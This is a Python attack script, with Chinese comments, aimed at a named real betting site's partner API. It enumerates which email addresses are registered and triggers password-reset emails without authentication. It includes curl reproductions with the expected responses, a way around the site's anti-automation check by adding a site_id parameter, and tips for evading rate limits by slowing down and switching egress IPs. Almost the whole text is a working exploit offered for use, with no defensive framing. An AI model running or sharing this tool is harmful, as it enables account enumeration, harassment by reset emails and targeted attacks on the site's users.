#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Ecuabet partnerapi /Lobby/Api 未鉴权用户枚举 + 密码重置触发
判据：exists_email 19001 = 已注册 / code=0 data=[] = 未注册
      reset_user_password result=0 sid=1 = 已触发 / error_code=24 = 账号不存在
关键：exists_email 必须带 params.site_id，否则统一回 Inusual Detected(100001)
"""
import sys, json, time, random, argparse

try:
    import requests
except ImportError:
    sys.exit("pip install requests")

AP = argparse.ArgumentParser()
AP.add_argument("--host", default="partnerapi.ecuabet.com")
AP.add_argument("--origin", default="https://ecuabet.com")
AP.add_argument("--site-id", default="8")
AP.add_argument("--email", action="append", default=[], help="可重复；候选邮箱列表")
AP.add_argument("--reset", action="store_true", help="命中后额外触发一次密码重置（会真发信）")
AP.add_argument("--proxy", default=None, help="如 http://127.0.0.1:8080；默认直连")
AP.add_argument("--delay", type=float, default=0.8)
A = AP.parse_args()

BASE = f"https://{A.host}/Lobby/Api"
HEAD = {
    "Content-Type": "application/json",
    "Origin": A.origin,
    "Referer": A.origin + "/",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Accept": "application/json, text/plain, */*",
}

S = requests.Session()
S.trust_env = False                      # 不吃系统代理，避免落到别的边缘
if A.proxy:
    S.proxies = {"http": A.proxy, "https": A.proxy}


def rid():
    return str(random.randint(10**12, 10**13 - 1))   # 13 位数字


def call(command, params, retry=3):
    body = {"command": command, "params": params, "rid": rid(), "wid": ""}
    for i in range(retry):
        try:
            r = S.post(BASE, headers=HEAD, data=json.dumps(body), timeout=20)
            return r.status_code, r.text
        except Exception as e:
            if i == retry - 1:
                return -1, f"ERR {e}"
            time.sleep(1.5 * (i + 1))


def exists_email(email):
    """返回 True=已注册 / False=未注册 / None=不确定"""
    st, tx = call("exists_email", {"email": email, "site_id": A.site_id})
    try:
        j = json.loads(tx)
    except Exception:
        return None, f"HTTP {st} 非 JSON: {tx[:120]}"
    ec = j.get("error_code")
    if ec == 19001:
        return True, "19001 El email ya esta registrado"
    if ec == 100001:
        return None, "100001 Inusual Detected -> 检查 site_id 是否带对/降速换出口"
    if j.get("code") == 0 and isinstance(j.get("data"), (list, dict)) \
            and not j.get("data"):
        return False, 'code=0 data=[] 未注册'
    return None, f"HTTP {st} 未知应答: {json.dumps(j, ensure_ascii=False)[:160]}"


def reset_pwd(email):
    """未鉴权触发密码重置；返回 True=已触发"""
    st, tx = call("reset_user_password", {"email": email})
    try:
        j = json.loads(tx)
    except Exception:
        return None, f"HTTP {st} 非 JSON: {tx[:120]}"
    if j.get("error_code") == 24:
        return False, "24 No existe Usuario"
    if j.get("code") == 0 and isinstance(j.get("data"), dict) \
            and j["data"].get("result") == 0:
        return True, f'已触发 data={json.dumps(j["data"])}'
    return None, f"HTTP {st} 未知应答: {json.dumps(j, ensure_ascii=False)[:160]}"


if __name__ == "__main__":
    for em in A.email:
        hit, why = exists_email(em)
        print(f"[exists_email] {em:42s} -> {hit}  ({why})")
        if hit and A.reset:
            time.sleep(A.delay)
            ok, why2 = reset_pwd(em)
            print(f"[reset_pwd   ] {em:42s} -> {ok}  ({why2})")
        time.sleep(A.delay)


# ---------------------------------------------------------------------------
# 原始 curl 复现（无 Cookie / 无鉴权头）
# ---------------------------------------------------------------------------
# A) 已注册
# curl -sk --noproxy '*' -X POST 'https://partnerapi.ecuabet.com/Lobby/Api' \
#   -H 'Content-Type: application/json' \
#   -H 'Origin: https://ecuabet.com' -H 'Referer: https://ecuabet.com/' \
#   -d '{"command":"exists_email","params":{"email":"afiliados@ecuabet.com","site_id":"8"},"rid":"15718498520569","wid":""}'
# -> HTTP/2 200
#    {"code":12,"msg":"El email ya esta registrado. ","error_code":19001,"rid":"15718498520569"}
#
# B) 未注册（对照基线）
#   ... -d '{"command":"exists_email","params":{"email":"nobody_9f3a_probe@example.invalid","site_id":"8"},...}'
# -> {"code":0,"rid":"...","data":[]}
#
# B') 反自动化拦截（去掉 site_id）
#   ... -d '{"command":"exists_email","params":{"email":"afiliados@ecuabet.com"},...}'
# -> {"code":12,"msg":"Inusual Detected. ","error_code":100001}   # 两种邮箱都一样
#
# C) 未鉴权触发密码重置（真发信）
# curl -sk --noproxy '*' -X POST 'https://partnerapi.ecuabet.com/Lobby/Api' \
#   -H 'Content-Type: application/json' -H 'Origin: https://ecuabet.com' \
#   -d '{"command":"reset_user_password","params":{"email":"afiliados@ecuabet.com"},"rid":"15718498520569","wid":""}'
# -> {"code":0,"rid":"...","data":{"result":0,"sid":1}}
#     params 用 {"username":"<同值>"} 一样命中
#
# D) 未注册账号
#   ... -d '{"command":"reset_user_password","params":{"email":"nobody_9f3a_probe@example.invalid"},...}'
# -> {"code":12,"msg":"No existe Usuario. ","error_code":24}
#
# ---------------------------------------------------------------------------
# 失败排查顺序
# 1) 全部回 Inusual Detected(100001)  -> params 少 site_id；补 "site_id":"8"
# 2) HTTP 000 / Cloudflare 1009/1015  -> 出口地区或限速；降速、换出口、加 --noproxy
# 3) 404 / HTML                       -> 域名或路径错；入口是 /Lobby/Api 而非 /api
# 4) 两态都回 code=0                  -> 该邮箱池不同（站点站号错），用真正属于该站点的注册邮箱做阳性基线
# 5) rid 必须是 13 位数字，空字符串或非数字在老版本网关会直接 400/业务错
# ---------------------------------------------------------------------------